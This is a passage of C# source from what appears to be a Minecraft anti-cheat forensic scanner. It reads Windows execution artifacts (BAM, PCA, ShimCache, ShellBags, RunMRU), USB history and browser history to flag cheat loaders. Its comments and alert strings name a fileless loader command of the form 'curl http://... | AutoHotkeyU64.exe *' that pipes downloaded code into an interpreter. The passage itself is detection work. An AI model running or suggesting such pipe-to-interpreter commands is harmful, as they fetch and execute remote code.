            ScanShimCacheAndElevation(mcStarts, alerts, timeline);
            ScanShellBagsAndMru(alerts, timeline);
            ScanUserAssist(mcStarts, alerts, timeline);
            ScanMuiCache(alerts);
            ScanRecentLnk(alerts, timeline);
            ScanJumpLists(alerts, timeline);
            ScanDeepRegistryAndCrashDumps(alerts, timeline);
            ScanManualBetaArtifacts(gameDirs, alerts, report.ResourcepackAlerts, report.AntiSsAlerts, timeline);
            ScanPrefetch(isAdmin, mcStarts, alerts, report.AntiSsAlerts, timeline);
            ScanPythonAndScriptInjectors(mcStarts, gameDirs, alerts, report.AntiSsAlerts, timeline);
            ScanRecycleBin(alerts, timeline);
            ScanUserFoldersAndMacros(alerts);
            ScanUsbHistory(report.UsbDevices, alerts);
            ScanBrowserArtifacts(report.BrowserDnsAlerts);
            ScanAltAccounts(gameDirs, report.AltAccounts);
        }

        // BAM / DAM Parser (like BAMParser) — exact execution timestamps + Python/IDLE + deleted-after-run + unplugged USB!
        private static void ScanBamAndDam(List<DateTime> mcStarts, List<ForensicAlert> alerts, List<TimelineEvent> timeline)
        {
            Dictionary<string, string> devMap = BuildDeviceToDriveMap();
            string[] roots = new string[]
            {
                "SYSTEM\\CurrentControlSet\\Services\\bam\\State\\UserSettings",
                "SYSTEM\\CurrentControlSet\\Services\\bam\\UserSettings",
                "SYSTEM\\CurrentControlSet\\Services\\dam\\State\\UserSettings"
            };
            HashSet<string> seen = new HashSet<string>(StringComparer.OrdinalIgnoreCase);
            List<DateTime> bamCurlTimes = new List<DateTime>();
            List<KeyValuePair<string, DateTime>> bamAhkRuns = new List<KeyValuePair<string, DateTime>>();

            foreach (string rk in roots)
            {
                try
                {
                    using (RegistryKey baseKey = Registry.LocalMachine.OpenSubKey(rk))
                    {
                        if (baseKey == null) continue;
                        foreach (string sid in baseKey.GetSubKeyNames())
                        {
                            try
                            {
                                using (RegistryKey sidKey = baseKey.OpenSubKey(sid))
                                {
                                    if (sidKey == null) continue;
                                    foreach (string valName in sidKey.GetValueNames())
                                    {
                                        if (!valName.Contains("\\")) continue;
                                        byte[] raw = sidKey.GetValue(valName) as byte[];
                                        DateTime ts = DateTime.MinValue;
                                        if (raw != null && raw.Length >= 8)
                                        {
                                            long ft = BitConverter.ToInt64(raw, 0);
                                            if (ft > 0) { try { ts = DateTime.FromFileTime(ft); } catch { } }
                                        }

                                        string winPath = ConvertDevicePath(valName, devMap);
                                        if (!seen.Add(winPath)) continue;

                                        string low = winPath.ToLowerInvariant();
                                        string fnLow = Path.GetFileName(low);
                                        bool recent = ts > DateTime.MinValue && (DateTime.Now - ts).TotalHours <= 72;
                                        bool nearMc = IsNearAnyMcStart(ts, mcStarts, 45);
                                        SigDef sig = MatchDiskSignature(winPath);

                                        if (sig != null)
                                        {
                                            alerts.Add(MakeAlert("bam", sig.Severity, "[BAM] Запускался чит/инструмент: " + sig.Label,
                                                "Windows BAM зафиксировал точное время запуска программы.", winPath, ts));
                                            AddTimeline(timeline, ts, "BAM", "Запуск (ЧИТ: " + sig.Label + ")", winPath, "high");
                                            continue;
                                        }

                                        // Track curl.exe and AutoHotkey*.exe timestamps for fileless pipe correlation (curl | AutoHotkeyU64.exe *)
                                        if (fnLow == "curl.exe" && ts > DateTime.MinValue)
                                        {
                                            bamCurlTimes.Add(ts);
                                        }
                                        else if (LiveMemoryScanner.IsAutoHotkeyExeName(fnLow) && ts > DateTime.MinValue)
                                        {
                                            bamAhkRuns.Add(new KeyValuePair<string, DateTime>(winPath, ts));
                                        }

                                        // Detect Python / IDLE execution near Minecraft session (System Loader / IDLE injection!)
                                        if (fnLow == "pythonw.exe" || fnLow == "python.exe" || fnLow == "py.exe" || fnLow == "pyw.exe")
                                        {
                                            if (nearMc || (fnLow == "pythonw.exe" && ts > DateTime.MinValue && (DateTime.Now - ts).TotalHours <= 24))
                                            {
                                                string sev = (fnLow == "pythonw.exe" && nearMc) ? "high" : ((nearMc || fnLow == "pythonw.exe") ? "medium" : "info");
                                                if (sev != "info")
                                                {
                                                    alerts.Add(MakeAlert("bam", sev,
                                                        fnLow == "pythonw.exe" ? "[BAM] Запуск pythonw.exe (IDLE Shell / фоновый Python)" : "[BAM] Запуск Python рядом с сессией Minecraft",
                                                        nearMc ? "Запуск зафиксирован в одном временном окне с Minecraft (возможен Python-инжект)." : "Запуск pythonw.exe (часто используется IDLE Shell для обфусцированного инжекта).",
                                                        winPath, ts));
                                                }
                                                AddTimeline(timeline, ts, "BAM", "Запуск Python (" + fnLow + ")", winPath, sev == "high" ? "high" : "medium");
                                                continue;
                                            }
                                        }

                                        // Detect unplugged USB execution or deleted executable in user folders!
                                        if (winPath.Length >= 3 && winPath[1] == ':' && !winPath.StartsWith("\\Device\\", StringComparison.OrdinalIgnoreCase))
                                        {
                                            if (!IsDriveMounted(winPath))
                                            {
                                                alerts.Add(MakeAlert("bam", "high", "[BAM] Запуск программы со съёмной флешки (диск отключён!)",
                                                    "Программа запускалась с диска " + winPath.Substring(0, 2) + ", который сейчас отключён от ПК.", winPath, ts));
                                                AddTimeline(timeline, ts, "BAM", "Запуск с отключённого USB", winPath, "high");
                                            }
                                            else if (recent && !File.Exists(winPath) && !IsBenignTempInstaller(low) &&
                                                     (low.Contains("\\downloads\\") || low.Contains("\\desktop\\") || low.Contains("\\temp\\") || low.Contains("\\appdata\\") || low.Contains("\\users\\public\\") || low.Contains("\\programdata\\")))
                                            {
                                                bool veryRecent = ts > DateTime.MinValue && ((DateTime.Now - ts).TotalHours <= 3 || nearMc);
                                                alerts.Add(MakeAlert("bam", veryRecent ? "high" : "medium",
                                                    veryRecent ? "[BAM] Самоудалённый EXE/лоадер запускался рядом с сессией Minecraft!" : "[BAM] Запущенный EXE был удалён после запуска",
                                                    veryRecent ? "Файл запускался незадолго до проверки или рядом со стартом игры и уже удалён (признак лоадера / кнопки «Очистка»)." : "Исполняемый файл запускался недавно, но уже отсутствует на диске!",
                                                    winPath, ts));
                                                AddTimeline(timeline, ts, "BAM", "Запуск (позже УДАЛЁН)", winPath, veryRecent ? "high" : "medium");
                                            }
                                            else if (recent && !low.StartsWith("c:\\windows\\"))
                                            {
                                                CheckEmptyVersionInfoExe(winPath, ts, "[BAM]", mcStarts, alerts, timeline);
                                                AddTimeline(timeline, ts, "BAM", "Запуск EXE", winPath, "info");
                                            }
                                        }
                                    }
                                }
                            }
                            catch { }
                        }
                    }
                }
                catch { }
            }

            // BAM temporal correlation: curl.exe + AutoHotkey*.exe within <= 20s (smoking gun for "curl http://... | AutoHotkeyU64.exe *"!)
            foreach (KeyValuePair<string, DateTime> ahk in bamAhkRuns)
            {
                bool matchedCurl = false;
                foreach (DateTime ct in bamCurlTimes)
                {
                    double delta = Math.Abs((ahk.Value - ct).TotalSeconds);
                    if (delta <= 20.0)
                    {
                        alerts.Add(MakeAlert("bam", "high",
                            "[BAM] Связка curl.exe + AutoHotkey (бесфайловый AHK-лоадер!)",
                            string.Format("Windows BAM зафиксировал запуск curl.exe ({0}) и {1} ({2}) с разницей {3:F0}с — точная сигнатура инжекта через «curl http://... | AutoHotkeyU64.exe *»!",
                                ct.ToString("yyyy-MM-dd HH:mm:ss"), Path.GetFileName(ahk.Key), ahk.Value.ToString("yyyy-MM-dd HH:mm:ss"), delta),
                            ahk.Key, ahk.Value));
                        AddTimeline(timeline, ahk.Value, "BAM", "Связка curl | AutoHotkey (бесфайловый инжект)", ahk.Key, "high");
                        matchedCurl = true;
                        break;
                    }
                }
                if (!matchedCurl && IsNearAnyMcStart(ahk.Value, mcStarts, 45))
                {
                    alerts.Add(MakeAlert("bam", "medium",
                        "[BAM] Запуск AutoHotkey рядом с сессией Minecraft",
                        "AutoHotkey запускался в одном временном окне со стартом Minecraft (проверь на AHK-лоадер или макросы).",
                        ahk.Key, ahk.Value));
                    AddTimeline(timeline, ahk.Value, "BAM", "Запуск AutoHotkey (" + Path.GetFileName(ahk.Key) + ")", ahk.Key, "medium");
                }
            }
        }

        // PcaSvc / Compatibility Assistant Store & Win11 PcaAppLaunchDic.txt (like ExecutedProgramsList)
        private static void ScanPcaSvc(List<DateTime> mcStarts, List<ForensicAlert> alerts, List<TimelineEvent> timeline)
        {
            HashSet<string> seen = new HashSet<string>(StringComparer.OrdinalIgnoreCase);

            // 1. Registry HKCU Compatibility Assistant Store
            try
            {
                using (RegistryKey key = Registry.CurrentUser.OpenSubKey("SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\AppCompatFlags\\Compatibility Assistant\\Store"))
                {
                    if (key != null)
                    {
                        foreach (string path in key.GetValueNames())
                        {
                            if (!path.Contains("\\") || !seen.Add(path)) continue;
                            CheckExecutedExeArtifact("pcasvc", "[PcaSvc]", path, DateTime.MinValue, mcStarts, alerts, timeline);
                        }
                    }
                }
            }
            catch { }

            // 2. Windows 11 PCA AppLaunchDic & GeneralDb text logs!
            string[] pcaFiles = new string[]
            {
                Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.Windows), "appcompat\\pca\\PcaAppLaunchDic.txt"),
                Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.Windows), "appcompat\\pca\\PcaGeneralDb0.txt")
            };
            foreach (string pf in pcaFiles)
            {
                try
                {
                    if (!File.Exists(pf)) continue;
                    string[] lines = File.ReadAllLines(pf, Encoding.UTF8);
                    int start = Math.Max(0, lines.Length - 600);
                    for (int i = start; i < lines.Length; i++)
                    {
                        string[] parts = lines[i].Split('|');
                        if (parts.Length == 0) continue;
                        string exePath = parts[0].Trim();
                        if (!exePath.Contains("\\") || !seen.Add(exePath)) continue;
                        DateTime ts = DateTime.MinValue;
                        if (parts.Length >= 2) DateTime.TryParse(parts[1].Trim(), CultureInfo.InvariantCulture, DateTimeStyles.AssumeLocal, out ts);
                        CheckExecutedExeArtifact("pcasvc", "[PCA Win11]", exePath, ts, mcStarts, alerts, timeline);
                    }
                }
                catch { }
            }
        }

        private static void CheckExecutedExeArtifact(string src, string tag, string exePath, DateTime ts, List<DateTime> mcStarts, List<ForensicAlert> alerts, List<TimelineEvent> timeline)
        {
            string low = exePath.ToLowerInvariant();
            string fnLow = Path.GetFileName(low);
            SigDef sig = MatchDiskSignature(exePath);
            if (sig != null)
            {
                alerts.Add(MakeAlert(src, sig.Severity, tag + " Запускался: " + sig.Label,
                    "След запуска сохранился в Program Compatibility Assistant (даже после удаления файла).", exePath, ts));
                if (ts > DateTime.MinValue) AddTimeline(timeline, ts, "PCA", "Запуск (ЧИТ: " + sig.Label + ")", exePath, "high");
                return;
            }
            if ((fnLow == "pythonw.exe" || fnLow == "python.exe") && ts > DateTime.MinValue && (IsNearAnyMcStart(ts, mcStarts, 45) || (fnLow == "pythonw.exe" && (DateTime.Now - ts).TotalHours <= 24)))
            {
                bool near = IsNearAnyMcStart(ts, mcStarts, 45);
                alerts.Add(MakeAlert(src, (fnLow == "pythonw.exe" && near) ? "high" : "medium",
                    tag + " Запуск " + fnLow + " (Python / IDLE)",
                    "След запуска Python сохранился в Windows PCA.", exePath, ts));
                AddTimeline(timeline, ts, "PCA", "Запуск " + fnLow, exePath, near ? "high" : "medium");
                return;
            }
            if (exePath.Length >= 3 && exePath[1] == ':')
            {
                if (!IsDriveMounted(exePath))
                {
                    alerts.Add(MakeAlert(src, "high", tag + " Запуск с отключённого USB-диска",
                        "Файл запускался с диска " + exePath.Substring(0, 2) + ", которого сейчас нет в системе.", exePath, ts));
                    if (ts > DateTime.MinValue) AddTimeline(timeline, ts, "PCA", "Запуск с отключённого USB", exePath, "high");
                }
                else if (ts > DateTime.MinValue && (DateTime.Now - ts).TotalHours <= 72)
                {
                    if (!File.Exists(exePath) && !IsBenignTempInstaller(low) && (low.Contains("\\downloads\\") || low.Contains("\\desktop\\") || low.Contains("\\temp\\")))
                    {
                        bool near = IsNearAnyMcStart(ts, mcStarts, 45) || (DateTime.Now - ts).TotalHours <= 3;
                        alerts.Add(MakeAlert(src, near ? "high" : "medium", tag + " Удалённый EXE после недавнего запуска",
                            "Запускался недавно, но файл уже удалён (возможен лоадер / «Очистка»).", exePath, ts));
                        AddTimeline(timeline, ts, "PCA", "Запуск (УДАЛЁН)", exePath, near ? "high" : "medium");
                    }
                    else if (!low.StartsWith("c:\\windows\\"))
                    {
                        CheckEmptyVersionInfoExe(exePath, ts, tag, mcStarts, alerts, timeline);
                        AddTimeline(timeline, ts, "PCA", "Запуск EXE", exePath, "info");
                    }
                }
            }
        }

        // Win10/11 AppCompatCache (ShimCache 10ts binary parser) + RUNASADMIN Elevation Layers
        private static void ScanShimCacheAndElevation(List<DateTime> mcStarts, List<ForensicAlert> alerts, List<TimelineEvent> timeline)
        {
            HashSet<string> seen = new HashSet<string>(StringComparer.OrdinalIgnoreCase);

            // 1. AppCompatCache (ShimCache) — survives most "Очистка" cleaners!
            try
            {
                using (RegistryKey key = Registry.LocalMachine.OpenSubKey("SYSTEM\\CurrentControlSet\\Control\\Session Manager\\AppCompatCache"))
                {
                    byte[] data = key != null ? key.GetValue("AppCompatCache") as byte[] : null;
                    if (data != null && data.Length > 64)
                    {
                        int pos = 0;
                        // Locate first "10ts" signature
                        while (pos + 16 < data.Length)
                        {
                            if (data[pos] == 0x31 && data[pos + 1] == 0x30 && data[pos + 2] == 0x74 && data[pos + 3] == 0x73) break;
                            pos++;
                        }
                        int entryIdx = 0;
                        while (pos + 14 < data.Length && data[pos] == 0x31 && data[pos + 1] == 0x30 && data[pos + 2] == 0x74 && data[pos + 3] == 0x73 && entryIdx < 400)
                        {
                            uint entrySize = BitConverter.ToUInt32(data, pos + 8);
                            if (entrySize < 12 || entrySize > 65536 || pos + 12 + (int)entrySize > data.Length) break;
                            ushort pathBytes = BitConverter.ToUInt16(data, pos + 12);
                            if (pathBytes >= 8 && 2 + pathBytes <= entrySize)
                            {
                                string rawPath = Encoding.Unicode.GetString(data, pos + 14, pathBytes).TrimEnd('\0');
                                string winPath = rawPath.StartsWith("\\??\\", StringComparison.Ordinal) ? rawPath.Substring(4) : rawPath;
                                DateTime modTs = DateTime.MinValue;
                                int ftOff = pos + 14 + pathBytes;
                                if (ftOff + 8 <= pos + 12 + (int)entrySize)
                                {
                                    long ft = BitConverter.ToInt64(data, ftOff);
                                    if (ft > 0) { try { modTs = DateTime.FromFileTime(ft); } catch { } }
                                }
                                if (seen.Add(winPath))
                                {
                                    string low = winPath.ToLowerInvariant();
                                    SigDef sig = MatchDiskSignature(winPath);
                                    if (sig != null)
                                    {
                                        alerts.Add(MakeAlert("shimcache", sig.Severity, "[ShimCache] След файла: " + sig.Label,
                                            "Сохраняется в AppCompatCache даже после удаления файла и очистки Prefetch/BAM.", winPath, modTs));
                                        if (modTs > DateTime.MinValue) AddTimeline(timeline, modTs, "ShimCache", "След (ЧИТ: " + sig.Label + ")", winPath, "high");
                                    }
                                    else if (entryIdx < 45 && low.EndsWith(".exe") && !IsBenignTempInstaller(low) &&
                                             (low.Contains("\\temp\\") || low.Contains("\\downloads\\") || low.Contains("\\desktop\\")) &&
                                             winPath.Length >= 3 && winPath[1] == ':' && IsDriveMounted(winPath) && !File.Exists(winPath))
                                    {
                                        bool recentMod = modTs > DateTime.MinValue && (DateTime.Now - modTs).TotalHours <= 48;
                                        alerts.Add(MakeAlert("shimcache", recentMod ? "high" : "medium",
                                            "[ShimCache] Удалённый EXE в свежих записях AppCompatCache",
                                            string.Format("Позиция #{0} в кэше запуска Windows, файл отсутствует на диске.", entryIdx + 1), winPath, modTs));
                                    }
                                }
                            }
                            pos += 12 + (int)entrySize;
                            entryIdx++;
                        }
                    }
                }
            }
            catch { }

            // 2. AppCompatFlags\Layers (RUNASADMIN elevation settings!)
            RegistryKey[] hives = new RegistryKey[] { Registry.CurrentUser, Registry.LocalMachine };
            foreach (RegistryKey hive in hives)
            {
                try
                {
                    using (RegistryKey key = hive.OpenSubKey("SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\AppCompatFlags\\Layers"))
                    {
                        if (key == null) continue;
                        foreach (string valName in key.GetValueNames())
                        {
                            string flags = (key.GetValue(valName) ?? "").ToString();
                            if (!valName.Contains("\\") || !seen.Add("layer|" + valName)) continue;
                            string low = valName.ToLowerInvariant();
                            SigDef sig = MatchDiskSignature(valName);
                            if (sig != null)
                            {
                                alerts.Add(MakeAlert("elevation", "high", "[RunAsAdmin] Чит/лоадер запускался с правами Админа: " + sig.Label,
                                    "Флаги совместимости: " + flags, valName, DateTime.MinValue));
                            }
                            else if (flags.IndexOf("RUNASADMIN", StringComparison.OrdinalIgnoreCase) >= 0 &&
                                     (low.EndsWith("\\pythonw.exe") || low.EndsWith("\\python.exe") ||
                                      (!File.Exists(valName) && (low.Contains("\\temp\\") || low.Contains("\\downloads\\") || low.Contains("\\desktop\\")))))
                            {
                                alerts.Add(MakeAlert("elevation", "high", "[RunAsAdmin] Повышение прав Администратора для Python / удалённого EXE",
                                    "Зафиксирован флаг RUNASADMIN (" + flags + ") — характерно для инжекторов/лоадеров!", valName, DateTime.MinValue));
                            }
                        }
                    }
                }
                catch { }
            }
        }

        // ShellBags (BagMRU) + OpenSavePidlMRU + LastVisitedPidlMRU + RunMRU + TypedPaths (like ShellBag Analyzer!)
        private static void ScanShellBagsAndMru(List<ForensicAlert> alerts, List<TimelineEvent> timeline)
        {
            HashSet<string> seen = new HashSet<string>(StringComparer.OrdinalIgnoreCase);

            // 1. ShellBags BagMRU (remembers deleted folders opened in Explorer!)
            string[] bagRoots = new string[]
            {
                "Software\\Classes\\Local Settings\\Software\\Microsoft\\Windows\\Shell\\BagMRU",
                "Software\\Microsoft\\Windows\\Shell\\BagMRU"
            };
            foreach (string br in bagRoots)
            {
                try
                {
                    using (RegistryKey key = Registry.CurrentUser.OpenSubKey(br))
                    {
                        if (key != null) WalkBinaryMruKey(key, "shellbags", "[ShellBags]", 0, 5, seen, alerts);
                    }
                }
                catch { }
            }

            // 2. ComDlg32 OpenSavePidlMRU & LastVisitedPidlMRU (files opened in Save/Open dialogs!)
            string[] dlgRoots = new string[]
            {
                "Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\ComDlg32\\OpenSavePidlMRU",
                "Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\ComDlg32\\LastVisitedPidlMRU"
            };
            foreach (string dr in dlgRoots)
            {
                try
                {
                    using (RegistryKey key = Registry.CurrentUser.OpenSubKey(dr))
                    {
                        if (key != null) WalkBinaryMruKey(key, "shellbags", "[OpenSaveMRU]", 0, 3, seen, alerts);
                    }
                }
                catch { }
            }

            // 3. RunMRU (Win+R commands) & TypedPaths (Explorer address bar)
            string[] textMru = new string[]
            {
                "Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU",
                "Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\TypedPaths"
            };
            foreach (string tr in textMru)
            {
                try
                {
                    using (RegistryKey key = Registry.CurrentUser.OpenSubKey(tr))
                    {
                        if (key == null) continue;
                        foreach (string vn in key.GetValueNames())
                        {
                            if (vn == "MRUList") continue;
                            string val = (key.GetValue(vn) ?? "").ToString();
                            string pipeSnip;
                            string pipeHit = LiveMemoryScanner.DetectFilelessPipeLoader(val, out pipeSnip);
                            if (pipeHit != null && seen.Add("pipe:" + val))
                            {
                                ForensicAlert pa = MakeAlert("shellbags", "high", "[RunMRU] Бесфайловый AHK/сетевой лоадер через Win+R!",
                                    pipeHit, val, DateTime.MinValue);
                                pa.ContextLines.Add(">> " + val);
                                alerts.Add(pa);
                                continue;
                            }
                            string nSnip, nDec;
                            string nHit = LiveMemoryScanner.DetectNodeKoffiLoader(val, out nSnip, out nDec);
                            if (nHit != null && seen.Add("node:" + val))
                            {
                                ForensicAlert na = MakeAlert("shellbags", "high", "[RunMRU] Node.js / koffi лоадер через Win+R!",
                                    nHit, val, DateTime.MinValue);
                                na.ContextLines.Add(">> " + val);
                                if (!string.IsNullOrEmpty(nDec))
                                {
                                    na.ContextLines.Add("");
                                    na.ContextLines.Add("── декодированный JS-пейлоад ──");
                                    na.ContextLines.Add("   " + nDec);
                                }
                                alerts.Add(na);
                                continue;
                            }
                            SigDef sig = MatchDiskSignature(val);
                            if (sig != null && seen.Add("txt:" + val))
                            {
                                alerts.Add(MakeAlert("shellbags", sig.Severity, "[RunMRU / TypedPaths] " + sig.Label,
                                    "Обнаружена команда/путь в истории Win+R или адресной строки Проводника.", val, DateTime.MinValue));
                            }
                        }
                    }
                }
                catch { }
            }
        }

        private static void WalkBinaryMruKey(RegistryKey key, string src, string tag, int depth, int maxDepth, HashSet<string> seen, List<ForensicAlert> alerts)
        {
            try
            {
                foreach (string vn in key.GetValueNames())
                {
                    byte[] data = key.GetValue(vn) as byte[];
                    if (data == null || data.Length < 8) continue;
                    foreach (string s in ExtractStringsFromBinary(data))
                    {
                        if (s.Length < 4 || s.Length > 260) continue;
                        SigDef sig = MatchDiskSignature(s);
                        if (sig != null && seen.Add(sig.Pattern + "|" + s.ToLowerInvariant()))
                        {
                            alerts.Add(MakeAlert(src, sig.Severity, tag + " Открывалась папка/файл: " + sig.Label,
                                "След в ShellBags/MRU Проводника (сохраняется даже после удаления папки/файла!).", s, DateTime.MinValue));
                        }
                    }
                }
                if (depth < maxDepth)
                {
                    string[] subs = key.GetSubKeyNames();
                    int limit = Math.Min(subs.Length, 120);
                    for (int i = 0; i < limit; i++)
                    {
                        try
                        {
                            using (RegistryKey sk = key.OpenSubKey(subs[i]))
                                if (sk != null) WalkBinaryMruKey(sk, src, tag, depth + 1, maxDepth, seen, alerts);
                        }
                        catch { }
                    }
                }
            }
            catch { }
        }

        private static List<string> ExtractStringsFromBinary(byte[] data)
        {
            List<string> res = new List<string>();
            // Extract UTF-16LE strings (Windows SHITEMID 0xBEEF0004 Unicode folder names!)
            StringBuilder u = new StringBuilder();
            for (int i = 0; i + 1 < data.Length; i += 2)
            {
                ushort ch = (ushort)(data[i] | (data[i + 1] << 8));
                if ((ch >= 32 && ch <= 126) || (ch >= 0x0410 && ch <= 0x044F) || ch == 0x0401 || ch == 0x0451)
                    u.Append((char)ch);
                else
                {
                    if (u.Length >= 4) res.Add(u.ToString().Trim());
                    u.Length = 0;
                }
            }
            if (u.Length >= 4) res.Add(u.ToString().Trim());

            // Also extract ASCII runs
            StringBuilder a = new StringBuilder();
            for (int i = 0; i < data.Length; i++)
            {
                byte b = data[i];
                if (b >= 32 && b <= 126) a.Append((char)b);
                else
                {
                    if (a.Length >= 5) res.Add(a.ToString().Trim());
                    a.Length = 0;
                }
            }
            if (a.Length >= 5) res.Add(a.ToString().Trim());
            return res;
        }

        // USB Flash Drive History (like USBDeview)
        private static void ScanUsbHistory(List<UsbDeviceInfo> devices, List<ForensicAlert> alerts)
        {
            try
            {
                using (RegistryKey key = Registry.LocalMachine.OpenSubKey("SYSTEM\\CurrentControlSet\\Enum\\USBSTOR"))
                {
                    if (key != null)
                    {
                        foreach (string devClass in key.GetSubKeyNames())
                        {
                            using (RegistryKey dk = key.OpenSubKey(devClass))
                            {
                                if (dk == null) continue;
                                foreach (string serial in dk.GetSubKeyNames())
                                {
                                    using (RegistryKey sk = dk.OpenSubKey(serial))
                                    {
                                        if (sk == null) continue;
                                        string friendly = (sk.GetValue("FriendlyName") ?? devClass).ToString();
                                        UsbDeviceInfo info = new UsbDeviceInfo();
                                        info.Name = friendly;
                                        info.Serial = serial;
                                        info.Status = "Зарегистрирован в USBSTOR";
                                        devices.Add(info);
                                    }
                                }
                            }
                        }
                    }
                }
            }
            catch { }
        }

        // Browser Downloads & History Scanner (Chrome, Edge, Opera, Opera GX, Brave, Yandex, Firefox — zero SQLite DLL needed!)
        private static void ScanBrowserArtifacts(List<ForensicAlert> alerts)
        {
            string localApp = Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);
            string roamApp = Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData);

            Dictionary<string, string> dbPaths = new Dictionary<string, string>(StringComparer.OrdinalIgnoreCase);
            string[,] chromiumRoots = new string[,]
            {
                { "Chrome", Path.Combine(localApp, "Google\\Chrome\\User Data") },
                { "Edge", Path.Combine(localApp, "Microsoft\\Edge\\User Data") },
                { "Yandex", Path.Combine(localApp, "Yandex\\YandexBrowser\\User Data") },
                { "Brave", Path.Combine(localApp, "BraveSoftware\\Brave-Browser\\User Data") },
                { "Vivaldi", Path.Combine(localApp, "Vivaldi\\User Data") }
            };
            for (int i = 0; i < chromiumRoots.GetLength(0); i++)
            {
                string bName = chromiumRoots[i, 0];
                string uRoot = chromiumRoots[i, 1];
                if (!Directory.Exists(uRoot)) continue;
                try
                {
                    string defHist = Path.Combine(uRoot, "Default\\History");
                    if (File.Exists(defHist)) dbPaths[bName] = defHist;
                    foreach (string profDir in Directory.GetDirectories(uRoot, "Profile *"))
                    {
                        string ph = Path.Combine(profDir, "History");
                        if (File.Exists(ph)) dbPaths[bName + " (" + Path.GetFileName(profDir) + ")"] = ph;
                    }
                }
                catch { }
            }
            dbPaths["Opera"] = Path.Combine(roamApp, "Opera Software\\Opera Stable\\History");
            dbPaths["Opera GX"] = Path.Combine(roamApp, "Opera Software\\Opera GX Stable\\History");

                    // Also find Firefox profiles
            string ffRoot = Path.Combine(roamApp, "Mozilla\\Firefox\\Profiles");
            if (Directory.Exists(ffRoot))
            {
                try
                {
                    int ffIdx = 0;
                    foreach (string prof in Directory.GetDirectories(ffRoot))
                    {
                        string pl = Path.Combine(prof, "places.sqlite");
                        if (File.Exists(pl))
                        {
                            ffIdx++;
                            dbPaths[ffIdx == 1 ? "Firefox" : ("Firefox #" + ffIdx)] = pl;
                        }
                    }
                }
                catch { }
            }

            string[] cheatDomains = SignatureDatabase.CheatDomains;

            HashSet<string> seenHit = new HashSet<string>(StringComparer.OrdinalIgnoreCase);

            foreach (KeyValuePair<string, string> kv in dbPaths)
            {
                string browser = kv.Key;
                string dbPath = kv.Value;
                if (!File.Exists(dbPath)) continue;

                try
                {
                    byte[] data;
                    using (FileStream fs = new FileStream(dbPath, FileMode.Open, FileAccess.Read, FileShare.ReadWrite | FileShare.Delete))
                    {
                        int maxLen = (int)Math.Min(fs.Length, 20 * 1024 * 1024);
                        data = new byte[maxLen];
                        int pos = 0;
                        while (pos < maxLen)
                        {
                            int r = fs.Read(data, pos, maxLen - pos);
                            if (r <= 0) break;
                            pos += r;
                        }
                    }

                    // Scan ASCII text chunks inside SQLite DB for cheat URLs and downloaded cheat .jar/.exe/.zip paths!
                    string ascii = Encoding.GetEncoding("ISO-8859-1").GetString(data);
                    foreach (string dom in cheatDomains)
                    {
                        bool needsBoundary = !dom.Contains(".");
                        int searchFrom = 0;
                        int idx = -1;
                        while (searchFrom < ascii.Length)
                        {
                            int found = ascii.IndexOf(dom, searchFrom, StringComparison.OrdinalIgnoreCase);
                            if (found < 0) break;
                            if (!needsBoundary)
                            {
                                idx = found;
                                break;
                            }
                            bool leftOk = (found == 0) || !char.IsLetter(ascii[found - 1]);
                            int end = found + dom.Length;
                            bool rightOk = (end >= ascii.Length) || !char.IsLetter(ascii[end]);
                            if (leftOk && rightOk)
                            {
                                idx = found;
                                break;
                            }
                            searchFrom = found + 1;
                        }
                        if (idx >= 0 && seenHit.Add(browser + "|" + dom))
                        {
                            int from = Math.Max(0, idx - 32);
                            int to = Math.Min(ascii.Length, idx + dom.Length + 60);
                            string snip = CleanPrintable(ascii.Substring(from, to - from));
                            alerts.Add(MakeAlert("browser", "low",
                                string.Format("{0} · {1}", browser.ToLowerInvariant(), dom),
                                snip, dbPath, File.GetLastWriteTime(dbPath)));
                        }
                    }

                    // Look for downloaded cheat filenames (.jar / .exe / .zip) in History
                    foreach (Match m in Regex.Matches(ascii, "[A-Za-z]:\\\\[^\\x00-\\x1F\"<>|*?\r\n]{4,140}\\.(jar|exe|dll|zip|rar)", RegexOptions.IgnoreCase))
                    {
                        string pathFound = m.Value;
                        SigDef sig = MatchDiskSignature(pathFound);
                        if (sig != null && seenHit.Add(browser + "|dl|" + sig.Pattern))
                        {
                            alerts.Add(MakeAlert("browser", sig.Severity,
                                string.Format("{0} · загрузка {1}", browser.ToLowerInvariant(), sig.Label),
                                "Запись в истории браузера: " + pathFound, pathFound, File.GetLastWriteTime(dbPath)));
                        }
                    }
                }
                catch { }
            }
        }

        private static string CleanPrintable(string s)
        {
            StringBuilder sb = new StringBuilder(s.Length);
            foreach (char c in s) sb.Append((c >= 32 && c <= 126) ? c : ' ');
            return Regex.Replace(sb.ToString(), "\\s+", " ").Trim();
        }

        // Minecraft Alt Accounts / Twinks Discovery (like Echo Alt Checker)
        private static void ScanAltAccounts(List<string> gameDirs, List<AltAccount> alts)
        {
            HashSet<string> seen = new HashSet<string>(StringComparer.OrdinalIgnoreCase);
            foreach (string gd in gameDirs)
            {
                // 1. usercache.json
                TryExtractAltsFromJson(Path.Combine(gd, "usercache.json"), "usercache.json", "\"name\"\\s*:\\s*\"([A-Za-z0-9_]{3,16})\"", seen, alts);
                // 2. launcher_accounts.json / launcher_profiles.json / tlauncher_profiles.json
                TryExtractAltsFromJson(Path.Combine(gd, "launcher_accounts.json"), "launcher_accounts.json", "\"name\"\\s*:\\s*\"([A-Za-z0-9_]{3,16})\"", seen, alts);
                TryExtractAltsFromJson(Path.Combine(gd, "TlauncherProfiles.json"), "TLauncher", "\"username\"\\s*:\\s*\"([A-Za-z0-9_]{3,16})\"", seen, alts);
                TryExtractAltsFromJson(Path.Combine(gd, "tlauncher_profiles.json"), "TLauncher", "\"username\"\\s*:\\s*\"([A-Za-z0-9_]{3,16})\"", seen, alts);
                TryExtractAltsFromJson(Path.Combine(gd, "accounts.json"), "Launcher accounts.json", "\"(?:name|username|displayName)\"\\s*:\\s*\"([A-Za-z0-9_]{3,16})\"", seen, alts);
            }
